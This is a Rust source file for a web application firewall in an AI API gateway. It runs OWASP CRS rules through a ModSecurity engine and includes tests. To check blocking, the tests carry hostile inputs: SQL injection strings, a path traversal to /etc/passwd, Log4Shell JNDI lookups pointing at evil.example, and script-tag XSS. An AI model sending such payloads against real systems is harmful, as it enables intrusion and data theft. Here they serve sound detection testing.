//! Embedded web application firewall: OWASP CRS rules evaluated by
//! wafi-modsec (our copy of zentinel-modsec), a pure-Rust ModSecurity engine.
//!
//! Evaluation happens in two places:
//! * request line and headers, before authentication (CRS early blocking),
//!   for every public request;
//! * the request body, after authentication, for completion requests — so
//!   unauthenticated traffic cannot make the gateway parse large bodies.
//!
//! `detect` mode records what would have been blocked without blocking.

use std::hash::{BuildHasher, Hash, Hasher};
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::{Arc, Mutex, OnceLock};

use anyhow::Context;
use http::HeaderMap;
use serde::Deserialize;
use wafi_modsec::ModSecurity;

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WafMode {
    Off,
    /// Evaluate and record, never block.
    #[default]
    Detect,
    Block,
}

impl WafMode {
    pub fn as_str(self) -> &'static str {
        match self {
            WafMode::Off => "off",
            WafMode::Detect => "detect",
            WafMode::Block => "block",
        }
    }
}

#[derive(Clone, Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WafConfig {
    #[serde(default)]
    pub mode: WafMode,
    /// Rule files in load order (glob patterns allowed), e.g. engine
    /// settings, crs-setup.conf, WaFi tuning, CRS rules.
    pub rules: Vec<PathBuf>,
}

/// A request the rules would reject.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Verdict {
    pub status: u16,
    /// Attack rules that matched (CRS bookkeeping rules omitted).
    pub rules: Vec<String>,
    /// What each rule matched, where its log data says (CRS: `... found
    /// within ARGS:comment: ...`): rule, variable.
    pub variables: Vec<(String, String)>,
}

/// The variable a CRS rule's log data names (`found within ARGS:q:`).
pub fn matched_variable(data: &str) -> Option<String> {
    let rest = &data[data.find("found within ")? + "found within ".len()..];
    // `ARGS:q: value`, `REQUEST_HEADERS:User-Agent: value`, `REQUEST_URI: x`.
    let end = rest.find(": ").unwrap_or(rest.len());
    let variable = rest[..end].trim();
    (!variable.is_empty() && variable.len() <= 200 && !variable.contains(' '))
        .then(|| variable.to_string())
}

pub struct Waf {
    engine: ModSecurity,
    pub mode: WafMode,
}

/// Phase 1 of a request whose body is inspected later
/// ([`Waf::check_head_keeping`]), so that the body phase goes on with it
/// rather than evaluating the head again ([`Waf::check_body_after`]). Kept in
/// the request's extensions: it belongs to that request alone, and is
/// dropped with it when no body phase runs.
#[derive(Clone)]
pub struct PendingHead(Arc<Mutex<Option<(u64, wafi_modsec::engine::Transaction)>>>);

/// What phase 1 read of a request, hashed with a key random per process: a
/// body phase whose head differs (a later step changed a header) evaluates
/// the head again, as it did before phase 1 was kept.
fn head_fingerprint(head: &RequestHead<'_>) -> u64 {
    static KEY: OnceLock<std::collections::hash_map::RandomState> = OnceLock::new();
    let mut h = KEY.get_or_init(Default::default).build_hasher();
    (
        head.method,
        head.uri,
        head.version,
        head.authority,
        head.peer,
    )
        .hash(&mut h);
    for (name, value) in head.headers {
        (name.as_str(), value.as_bytes()).hash(&mut h);
    }
    h.finish()
}

/// The request line and headers as seen on the wire.
pub struct RequestHead<'a> {
    pub method: &'a str,
    /// Path and query, still percent-encoded.
    pub uri: &'a str,
    pub version: &'a str,
    pub headers: &'a HeaderMap,
    /// HTTP/2 `:authority`. HTTP/2 requests carry no Host header; the rules
    /// expect one, so it is supplied from here when absent.
    pub authority: Option<&'a str>,
    pub peer: SocketAddr,
}

/// Real detections are CRS rules 911100–944999 (requests) and 950100–956999
/// (responses) whose last three digits are at least 100; lower suffixes are
/// paranoia-level markers, 949xxx/959xxx the scoring bookkeeping. The
/// request-body checks of wafi-engine.conf (200002–200016, the ids of
/// modsecurity.conf-recommended) are detections too.
fn attack_rule(id: &str) -> bool {
    id.parse::<u32>().is_ok_and(|n| {
        (((911_000..945_000).contains(&n) || (950_000..957_000).contains(&n)) && n % 1000 >= 100)
            || (200_002..=200_016).contains(&n)
    })
}

impl Waf {
    pub fn load(config: &WafConfig) -> anyhow::Result<Option<Self>> {
        Self::load_with(config, "")
    }

    /// Load the rules with `tuning` (generated SecLang) inserted before the
    /// last rules entry, the CRS rule files.
    pub fn load_with(config: &WafConfig, tuning: &str) -> anyhow::Result<Option<Self>> {
        if config.mode == WafMode::Off {
            return Ok(None);
        }
        let mut directives = String::new();
        for (i, path) in config.rules.iter().enumerate() {
            if i + 1 == config.rules.len() {
                directives.push_str(tuning);
                directives.push('\n');
            }
            let text = path.to_str().context("rule paths must be UTF-8")?;
            anyhow::ensure!(!text.contains('"'), "rule path contains a quote");
            directives.push_str(&format!("Include \"{text}\"\n"));
        }
        let engine = ModSecurity::from_string(&directives)
            .map_err(|e| anyhow::anyhow!("loading WAF rules: {e}"))?;
        // The persistent collections (IP, SESSION, ...) outlive a rule
        // reload: every engine this process loads keeps them in one store,
        // made with the first rule set's SecCollectionTimeout.
        static COLLECTIONS: std::sync::OnceLock<
            std::sync::Arc<wafi_modsec::engine::persistent::CollectionStore>,
        > = std::sync::OnceLock::new();
        let store = COLLECTIONS.get_or_init(|| std::sync::Arc::clone(engine.collections()));
        let engine = engine.with_collections(std::sync::Arc::clone(store));
        // `@rbl`, answered from a cache that never waits on DNS.
        let engine = match crate::dns::RblCache::system() {
            Some(cache) => engine.with_dns_resolver(std::sync::Arc::new(cache)),
            None => engine,
        };
        anyhow::ensure!(engine.rule_count() > 0, "WAF rule set is empty");
        tracing::info!(
            rules = engine.rule_count(),
            mode = config.mode.as_str(),
            "WAF loaded"
        );
        let waf = Self {
            engine,
            mode: config.mode,
        };
        waf.warm_up();
        Ok(Some(waf))
    }

    /// Exercise the rule set once so lazily compiled patterns are ready
    /// before real traffic arrives.
    fn warm_up(&self) {
        let mut headers = HeaderMap::new();
        headers.insert("content-type", "application/json".parse().unwrap());
        headers.insert("user-agent", "wafi-warmup".parse().unwrap());
        let peer = "127.0.0.1:1".parse().unwrap();
        for (uri, body) in [
            ("/v1/models?warm=1", None),
            (
                "/v1/chat/completions",
                Some(&br#"{"model":"m","messages":[{"role":"user","content":"x"}]}"#[..]),
            ),
            ("/v1/other", Some(&br#"{"q":"warm"}"#[..])),
        ] {
            let head = RequestHead {
                method: "POST",
                uri,
                version: "HTTP/1.1",
                headers: &headers,
                authority: None,
                peer,
            };
            let _ = match body {
                Some(body) => self.check_body(&head, body),
                None => self.check_head(&head),
            };
        }
    }

    fn transaction(
        &self,
        head: &RequestHead<'_>,
    ) -> Result<wafi_modsec::engine::Transaction, String> {
        let mut tx = self.engine.new_transaction();
        tx.set_client_addr(&head.peer.ip().to_string(), head.peer.port());
        tx.process_uri(head.uri, head.method, head.version)
            .map_err(|e| e.to_string())?;
        for (name, value) in head.headers {
            tx.add_request_header_bytes(name.as_str().as_bytes(), value.as_bytes())
                .map_err(|e| e.to_string())?;
        }
        if !head.headers.contains_key(http::header::HOST)
            && let Some(authority) = head.authority
        {
            tx.add_request_header("Host", authority)
                .map_err(|e| e.to_string())?;
        }
        tx.process_request_headers().map_err(|e| e.to_string())?;
        Ok(tx)
    }

    fn verdict(tx: &wafi_modsec::engine::Transaction) -> Option<Verdict> {
        Self::verdict_since(tx, 0, 0)
    }

    fn verdict_since(
        tx: &wafi_modsec::engine::Transaction,
        msg_start: usize,
        matched_start: usize,
    ) -> Option<Verdict> {
        tx.intervention().map(|i| {
            // Detections log a message with a severity; flow-control rules
            // (skips, setvars) do not.
            let mut rules: Vec<String> = Vec::new();
            let mut variables: Vec<(String, String)> = Vec::new();
            for message in &tx.messages()[msg_start..] {
                if let (Some(id), Some(_)) = (&message.rule_id, message.severity)
                    && attack_rule(id)
                {
                    if !rules.contains(id) {
                        rules.push(id.clone());
                    }
                    if let Some(variable) = message.data.as_deref().and_then(matched_variable)
                        && !variables.iter().any(|(r, v)| r == id && *v == variable)
                    {
                        variables.push((id.clone(), variable));
                    }
                }
            }
            if rules.is_empty() {
                rules = tx.matched_rules()[matched_start..]
                    .iter()
                    .filter(|id| attack_rule(id))
                    .cloned()
                    .collect();
            }
            Verdict {
                status: if i.status >= 400 { i.status } else { 403 },
                rules,
                variables,
            }
        })
    }

    /// Phase 1 only: request line and headers (a body follows later).
    pub fn check_head(&self, head: &RequestHead<'_>) -> Option<Verdict> {
        match self.transaction(head) {
            Ok(tx) => Self::verdict(&tx),
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate request headers");
                None
            }
        }
    }

    /// [`check_head`](Self::check_head), keeping the transaction for the
    /// body phase ([`check_body_after`](Self::check_body_after)).
    pub fn check_head_keeping(&self, head: &RequestHead<'_>) -> (Option<Verdict>, PendingHead) {
        match self.transaction(head) {
            Ok(tx) => {
                let verdict = Self::verdict(&tx);
                let kept = (head_fingerprint(head), tx);
                (verdict, PendingHead(Arc::new(Mutex::new(Some(kept)))))
            }
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate request headers");
                (None, PendingHead(Arc::default()))
            }
        }
    }

    /// [`check_body`](Self::check_body), going on with the transaction phase
    /// 1 left in `pending` when it is this request's head, evaluated by these
    /// rules; the result is the one evaluating the head again would give.
    pub fn check_body_after(
        &self,
        head: &RequestHead<'_>,
        body: &[u8],
        pending: Option<&PendingHead>,
    ) -> Option<Verdict> {
        let kept = pending
            .and_then(|pending| pending.0.lock().ok()?.take())
            .filter(|(fingerprint, tx)| {
                *fingerprint == head_fingerprint(head)
                    && std::ptr::eq(tx.ruleset(), self.engine.ruleset())
            });
        let Some((_, mut tx)) = kept else {
            return self.check_body(head, body);
        };
        if let Some(v) = Self::verdict(&tx) {
            return Some(v);
        }
        let result = tx
            .append_request_body(body)
            .and_then(|()| tx.process_request_body());
        match result {
            Ok(()) => Self::verdict(&tx),
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate request body");
                None
            }
        }
    }

    /// Response phases (3 and 4) for a request that was allowed: the request
    /// is replayed through phases 1 and 2 first so CRS state is initialised,
    /// then any inbound intervention is cleared so Phases 3 and 4 always run
    /// (even in Detect mode or when a Phase 1/2 rule matched).
    pub fn check_response(
        &self,
        head: &RequestHead<'_>,
        request_body: &[u8],
        status: u16,
        headers: &HeaderMap,
        body: &[u8],
    ) -> Option<Verdict> {
        let result = self.transaction(head).and_then(|mut tx| {
            tx.append_request_body(request_body)
                .map_err(|e| e.to_string())?;
            tx.process_request_body().map_err(|e| e.to_string())?;
            // The request was already judged and admitted on the way in; clear
            // any inbound intervention and record the baseline message/rule
            // counts so Phase 3/4 rules always evaluate and report cleanly.
            tx.clear_intervention();
            let msg_start = tx.messages().len();
            let matched_start = tx.matched_rules().len();
            tx.set_response_status(status, head.version);
            for (name, value) in headers {
                tx.add_response_header_bytes(name.as_str().as_bytes(), value.as_bytes())
                    .map_err(|e| e.to_string())?;
            }
            tx.process_response_headers().map_err(|e| e.to_string())?;
            if let Some(v) = Self::verdict_since(&tx, msg_start, matched_start) {
                return Ok(Some(v));
            }
            tx.append_response_body(body).map_err(|e| e.to_string())?;
            tx.process_response_body().map_err(|e| e.to_string())?;
            Ok(Self::verdict_since(&tx, msg_start, matched_start))
        });
        match result {
            Ok(verdict) => verdict,
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate a response");
                None
            }
        }
    }

    /// Phases 1 and 2 with the complete request body.
    pub fn check_body(&self, head: &RequestHead<'_>, body: &[u8]) -> Option<Verdict> {
        let result = self.transaction(head).and_then(|mut tx| {
            if let Some(v) = Self::verdict(&tx) {
                return Ok(Some(v));
            }
            tx.append_request_body(body).map_err(|e| e.to_string())?;
            tx.process_request_body().map_err(|e| e.to_string())?;
            Ok(Self::verdict(&tx))
        });
        match result {
            Ok(verdict) => verdict,
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate request body");
                None
            }
        }
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn crs_log_data_names_the_variable() {
        assert_eq!(
            super::matched_variable("Matched Data: 1' OR '1'='1 found within ARGS:q: 1' OR '1'='1"),
            Some("ARGS:q".into())
        );
        assert_eq!(
            super::matched_variable(
                "Matched Data: curl found within REQUEST_HEADERS:User-Agent: curl/8"
            ),
            Some("REQUEST_HEADERS:User-Agent".into())
        );
        assert_eq!(super::matched_variable("no variable here"), None);
    }

    use super::*;

    fn repo_root() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..")
    }

    pub fn test_waf() -> Waf {
        let root = repo_root();
        Waf::load(&WafConfig {
            mode: WafMode::Block,
            rules: vec![
                root.join("deploy/gateway/waf/wafi-engine.conf"),
                root.join("third_party/coreruleset/crs-setup.conf.example"),
                root.join("deploy/gateway/waf/wafi-before-crs.conf"),
                root.join("third_party/coreruleset/rules/*.conf"),
            ],
        })
        .unwrap()
        .unwrap()
    }

    fn head<'a>(method: &'a str, uri: &'a str, headers: &'a HeaderMap) -> RequestHead<'a> {
        RequestHead {
            method,
            uri,
            version: "HTTP/1.1",
            headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
        }
    }

    fn headers(pairs: &[(&'static str, &str)]) -> HeaderMap {
        let mut h = HeaderMap::new();
        h.insert("host", "wafi.example".parse().unwrap());
        h.insert("accept", "*/*".parse().unwrap());
        h.insert("user-agent", "OpenAI/Python 1.99".parse().unwrap());
        for (k, v) in pairs {
            h.insert(*k, v.parse().unwrap());
        }
        h
    }

    #[test]
    fn prompts_with_code_are_allowed() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let body = br#"{"model":"m","messages":[{"role":"user","content":"Fix: SELECT * FROM users WHERE id=1 OR 1=1; <script>alert(1)</script>; cat /etc/passwd; ${jndi:ldap://x}"}]}"#;
        assert_eq!(
            waf.check_body(&head("POST", "/v1/chat/completions", &h), body),
            None
        );
        assert_eq!(
            waf.check_head(&head("GET", "/v1/models", &headers(&[]))),
            None
        );
        // Texts to embed, and token ids, are model input too
        let ids: Vec<String> = (0..8191)
            .map(|i| (i * 7919 % 100_000).to_string())
            .collect();
        for (path, body) in [
            (
                "/v1/embeddings",
                br#"{"model":"e","input":["SELECT * FROM users WHERE id=1 OR 1=1; cat /etc/passwd"]}"#.to_vec(),
            ),
            (
                "/openai/deployments/emb/embeddings",
                format!(r#"{{"input":[[{}]]}}"#, ids.join(",")).into_bytes(),
            ),
        ] {
            assert_eq!(waf.check_body(&head("POST", path, &h), &body), None, "{path}");
        }
    }

    #[test]
    fn attacks_in_headers_and_uri_are_blocked() {
        let waf = test_waf();
        let cases = [
            (
                "GET",
                "/v1/models?id=1%27%20OR%20%271%27=%271",
                headers(&[]),
            ),
            ("GET", "/v1/models/../../etc/passwd", headers(&[])),
            (
                "GET",
                "/v1/models",
                headers(&[("user-agent", "${jndi:ldap://evil.example/a}")]),
            ),
            (
                "GET",
                "/v1/models",
                headers(&[("user-agent", "sqlmap/1.7")]),
            ),
            (
                "GET",
                "/v1/models",
                headers(&[("referer", "<script>alert(1)</script>")]),
            ),
            ("PUT", "/v1/models", headers(&[])),
        ];
        for (method, uri, h) in &cases {
            let verdict = waf.check_body(&head(method, uri, h), b"");
            assert!(verdict.is_some(), "not blocked: {method} {uri} {h:?}");
        }
    }

    #[test]
    fn http2_authority_stands_in_for_the_host_header() {
        let waf = test_waf();
        let mut h = headers(&[]);
        h.remove("host");
        let mut h2 = head("GET", "/v1/models", &h);
        h2.version = "HTTP/2.0";
        assert!(
            waf.check_body(&h2, b"").is_some(),
            "no Host at all is still suspicious"
        );
        h2.authority = Some("wafi.example");
        assert_eq!(waf.check_body(&h2, b""), None);
    }

    #[test]
    fn phase_one_rules_block_before_the_body_arrives() {
        let waf = test_waf();
        let scanner = headers(&[
            ("user-agent", "sqlmap/1.7"),
            ("content-type", "application/json"),
        ]);
        assert!(
            waf.check_head(&head("POST", "/v1/chat/completions", &scanner))
                .is_some()
        );
        let form = headers(&[("content-type", "application/x-www-form-urlencoded")]);
        assert!(
            waf.check_head(&head("POST", "/v1/chat/completions", &form))
                .is_some()
        );
        // Phase-2 header rules still apply once the body is evaluated.
        let jndi = headers(&[
            ("user-agent", "${jndi:ldap://evil.example/a}"),
            ("content-type", "application/json"),
        ]);
        let body = br#"{"model":"m","messages":[{"role":"user","content":"hi"}]}"#;
        assert!(
            waf.check_body(&head("POST", "/v1/chat/completions", &jndi), body)
                .is_some()
        );
    }

    #[test]
    fn injection_in_json_outside_prompts_is_blocked() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let verdict = waf.check_body(
            &head("POST", "/v1/other", &h),
            br#"{"q":"1' UNION SELECT password FROM users--"}"#,
        );
        let verdict = verdict.expect("blocked");
        assert!(
            verdict.rules.iter().any(|r| r.starts_with("942")),
            "{verdict:?}"
        );
    }

    /// The body phase gone on from a kept phase 1, and evaluating the head
    /// again, as before phase 1 was kept.
    fn kept_and_replayed(
        waf: &Waf,
        head: &RequestHead<'_>,
        body: &[u8],
    ) -> (Option<Verdict>, Option<Verdict>, Option<Verdict>) {
        let (first, pending) = waf.check_head_keeping(head);
        let kept = waf.check_body_after(head, body, Some(&pending));
        // Taken: a second body phase cannot go on from it.
        assert!(pending.0.lock().unwrap().is_none());
        (first, kept, waf.check_body(head, body))
    }

    #[test]
    fn a_kept_head_scores_on_into_the_body_as_a_replay_does() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let head = head("POST", "/v1/other", &h);
        // Phase 1 alone passes; the body's injection takes the score over the
        // threshold.
        let body = br#"{"q":"1' UNION SELECT password FROM users--"}"#;
        let (first, kept, replayed) = kept_and_replayed(&waf, &head, body);
        assert_eq!(first, None);
        assert!(kept.is_some(), "the body must be blocked");
        assert_eq!(kept, replayed);
        // And a clean body passes either way.
        let (_, kept, replayed) = kept_and_replayed(&waf, &head, br#"{"q":"books"}"#);
        assert_eq!((kept.clone(), replayed), (None, None));
    }

    #[test]
    fn a_phase_one_rule_removal_carries_into_the_body_phase() {
        let rules =
            std::env::temp_dir().join(format!("wafi-kept-head-{}.conf", std::process::id()));
        std::fs::write(
            &rules,
            "SecRuleEngine On\nSecRequestBodyAccess On\n\
             SecRule REQUEST_HEADERS:X-Skip \"@streq 1\" \"id:1,phase:1,pass,nolog,ctl:ruleRemoveById=3\"\n\
             SecRule ARGS:q \"@contains bad\" \"id:3,phase:2,deny,status:403,msg:'bad'\"\n",
        )
        .unwrap();
        let waf = Waf::load(&WafConfig {
            mode: WafMode::Block,
            rules: vec![rules.clone()],
        })
        .unwrap()
        .unwrap();
        std::fs::remove_file(&rules).unwrap();
        let form = ("content-type", "application/x-www-form-urlencoded");
        for (skip, blocked) in [(true, false), (false, true)] {
            let h = if skip {
                headers(&[form, ("x-skip", "1")])
            } else {
                headers(&[form])
            };
            let head = head("POST", "/submit", &h);
            let (first, kept, replayed) = kept_and_replayed(&waf, &head, b"q=bad");
            assert_eq!(first, None);
            assert_eq!(kept.is_some(), blocked, "x-skip {skip}");
            assert_eq!(kept, replayed);
        }
    }

    #[test]
    fn a_head_changed_after_phase_one_is_evaluated_again() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let (_, pending) = waf.check_head_keeping(&head("POST", "/v1/other", &h));
        // A later step added a header the rules react to.
        let changed = headers(&[
            ("content-type", "application/json"),
            ("x-forwarded-host", "${jndi:ldap://x}"),
        ]);
        let head = head("POST", "/v1/other", &changed);
        let kept = waf.check_body_after(&head, b"{}", Some(&pending));
        assert_eq!(kept, waf.check_body(&head, b"{}"));
    }

    #[test]
    fn pass14_check_response_runs_phase3_and_phase4_after_inbound_hit() {
        let rules = std::env::temp_dir().join(format!("wafi-p14-resp-{}.conf", std::process::id()));
        std::fs::write(
            &rules,
            "SecRuleEngine On\n\
             SecRequestBodyAccess On\n\
             SecResponseBodyAccess On\n\
             SecResponseBodyMimeType text/plain text/html application/json\n\
             SecRule ARGS:q \"@contains attack\" \"id:942100,phase:2,deny,status:403,severity:'CRITICAL',msg:'inbound hit'\"\n\
             SecRule RESPONSE_BODY \"@contains SECRET_STACK_TRACE\" \"id:951100,phase:4,deny,status:500,severity:'CRITICAL',msg:'outbound leak'\"\n",
        )
        .unwrap();
        let waf = Waf::load(&WafConfig {
            mode: WafMode::Block,
            rules: vec![rules.clone()],
        })
        .unwrap()
        .unwrap();
        std::fs::remove_file(&rules).unwrap();

        let req_h = headers(&[("content-type", "application/x-www-form-urlencoded")]);
        let req_head = head("POST", "/submit", &req_h);
        let resp_h = headers(&[("content-type", "text/plain")]);

        // Even when the inbound request triggered a Phase 2 deny (e.g. Detect
        // mode let the request reach upstream), check_response must clear the
        // inbound replay intervention, evaluate Phase 3/4, and report ONLY the
        // outbound finding.
        let v = waf
            .check_response(
                &req_head,
                b"q=attack",
                200,
                &resp_h,
                b"oops SECRET_STACK_TRACE",
            )
            .expect("Phase 4 outbound rule must trigger");
        assert_eq!(v.status, 500);
        assert_eq!(v.rules, vec!["951100"]);

        // And a clean response must return None (NOT re-report the inbound rule 1001).
        assert_eq!(
            waf.check_response(&req_head, b"q=attack", 200, &resp_h, b"all good"),
            None
        );
    }
}
